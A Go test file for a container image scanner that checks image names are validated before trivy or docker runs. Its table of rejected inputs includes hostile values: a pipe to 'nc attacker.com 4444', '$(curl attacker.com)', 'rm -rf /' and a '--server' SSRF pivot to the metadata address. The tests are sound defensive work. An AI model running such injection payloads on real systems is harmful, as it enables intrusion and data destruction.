package scanner

import (
	"context"
	"os/exec"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
)

// TestValidateImageName exercises every branch of ValidateImageName: valid
// docker image references (happy path) and hostile inputs that would be
// interpreted as extra trivy/docker CLI flags if passed through unchecked
// (argument injection → SSRF pivot via trivy's --server flag, since the
// scan container has the Docker socket mounted).
func TestValidateImageName(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		image   string
		wantErr bool
	}{
		// ── Happy path ──────────────────────────────────────────────────
		{name: "simple name", image: "alpine", wantErr: false},
		{name: "name with tag", image: "nginx:1.25", wantErr: false},
		{name: "name with registry and port", image: "registry.example.com:5000/team/app:latest", wantErr: false},
		{name: "name with nested path", image: "docker.io/library/ubuntu:22.04", wantErr: false},
		{name: "name with digest", image: "alpine@sha256:" + strings.Repeat("a", 64), wantErr: false},
		{name: "name with underscores and dots", image: "my_app.service:v1.2.3", wantErr: false},

		// ── Hostile path: argument/flag injection ──────────────────────
		{name: "leading dash (flag-like)", image: "-v", wantErr: true},
		{name: "trivy --server SSRF pivot", image: "--server=http://169.254.169.254", wantErr: true},
		{name: "double dash flag", image: "--output=/etc/passwd", wantErr: true},
		{name: "shell metacharacters", image: "alpine;rm -rf /", wantErr: true},
		{name: "pipe injection", image: "alpine|nc attacker.com 4444", wantErr: true},
		{name: "command substitution", image: "$(curl attacker.com)", wantErr: true},
		{name: "backtick substitution", image: "`whoami`", wantErr: true},
		{name: "space-containing value", image: "alpine latest", wantErr: true},
		{name: "newline injection", image: "alpine\n--server=http://evil", wantErr: true},
		{name: "empty string", image: "", wantErr: true},
		{name: "only whitespace", image: "   ", wantErr: true},
		{name: "digest too short", image: "alpine@sha256:abc123", wantErr: true},
		{name: "path traversal", image: "../../etc/passwd", wantErr: true},
	}

	for _, tc := range tests {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			err := ValidateImageName(tc.image)
			if tc.wantErr {
				assert.Error(t, err, "ValidateImageName(%q) should be rejected", tc.image)
			} else {
				assert.NoError(t, err, "ValidateImageName(%q) should be accepted", tc.image)
			}
		})
	}
}

// TestScanImageFunc_RejectsHostileImageNameBeforeExec confirms ScanImageFunc
// validates the image name and never spawns a subprocess for a hostile value
// — closing the argument-injection path even if a caller forgets to validate
// upstream.
func TestScanImageFunc_RejectsHostileImageNameBeforeExec(t *testing.T) {
	origExec := execCommandContext
	defer func() { execCommandContext = origExec }()

	execCalled := false
	execCommandContext = func(ctx context.Context, command string, args ...string) *exec.Cmd {
		execCalled = true
		return mockExecCommandContext(ctx, command, args...)
	}

	_, err := ScanImageFunc(context.Background(), nil, "--server=http://169.254.169.254")
	assert.Error(t, err)
	assert.False(t, execCalled, "docker/trivy subprocess must never be spawned for a rejected image name")
}

// TestScanImageFunc_ImageNameNeverReachesArgv confirms that no image name is
// ever placed on the docker/trivy command line: the image is exported through
// the Docker API and the scanner only receives a fixed in-container path, so an
// image name can never be parsed as a docker or trivy flag, even if
// ValidateImageName's allow-list is ever loosened by mistake.
func TestScanImageFunc_ImageNameNeverReachesArgv(t *testing.T) {
	origExec := execCommandContext
	defer func() { execCommandContext = origExec }()

	var capturedArgs []string
	execCommandContext = func(ctx context.Context, command string, args ...string) *exec.Cmd {
		capturedArgs = append([]string{}, args...)
		return mockExecCommandContext(ctx, command, args...)
	}

	_, err := ScanImageFunc(context.Background(), nil, "alpine:3.19")
	assert.NoError(t, err)
	assert.NotContains(t, capturedArgs, "alpine:3.19")
	assert.NotContains(t, strings.Join(capturedArgs, " "), "alpine")
	assert.Equal(t, "/input/image.tar", optionValue(capturedArgs, "--input"))
}

// TestScanImageFunc_PinsScannerImage confirms the scanner image is the
// digest-pinned default, can be overridden by a well-formed TRIVY_IMAGE, and
// ignores a hostile override.
func TestScanImageFunc_PinsScannerImage(t *testing.T) {
	origExec := execCommandContext
	defer func() { execCommandContext = origExec }()

	var capturedArgs []string
	execCommandContext = func(ctx context.Context, command string, args ...string) *exec.Cmd {
		capturedArgs = append([]string{}, args...)
		return mockExecCommandContext(ctx, command, args...)
	}

	tests := []struct {
		name     string
		override string
		want     string
	}{
		{"default is pinned by digest", "", defaultTrivyImage},
		{"valid override is honoured", "registry.local:5000/sec/trivy:0.58.0", "registry.local:5000/sec/trivy:0.58.0"},
		{"flag-like override is ignored", "--privileged", defaultTrivyImage},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("TRIVY_IMAGE", tc.override)
			_, err := ScanImageFunc(context.Background(), nil, "alpine:3.19")
			assert.NoError(t, err)
			assert.Contains(t, capturedArgs, tc.want)
			assert.Contains(t, capturedArgs, "no-new-privileges")
			assert.NotContains(t, capturedArgs, "aquasec/trivy:latest")
		})
	}
	assert.Contains(t, defaultTrivyImage, "@sha256:")
}
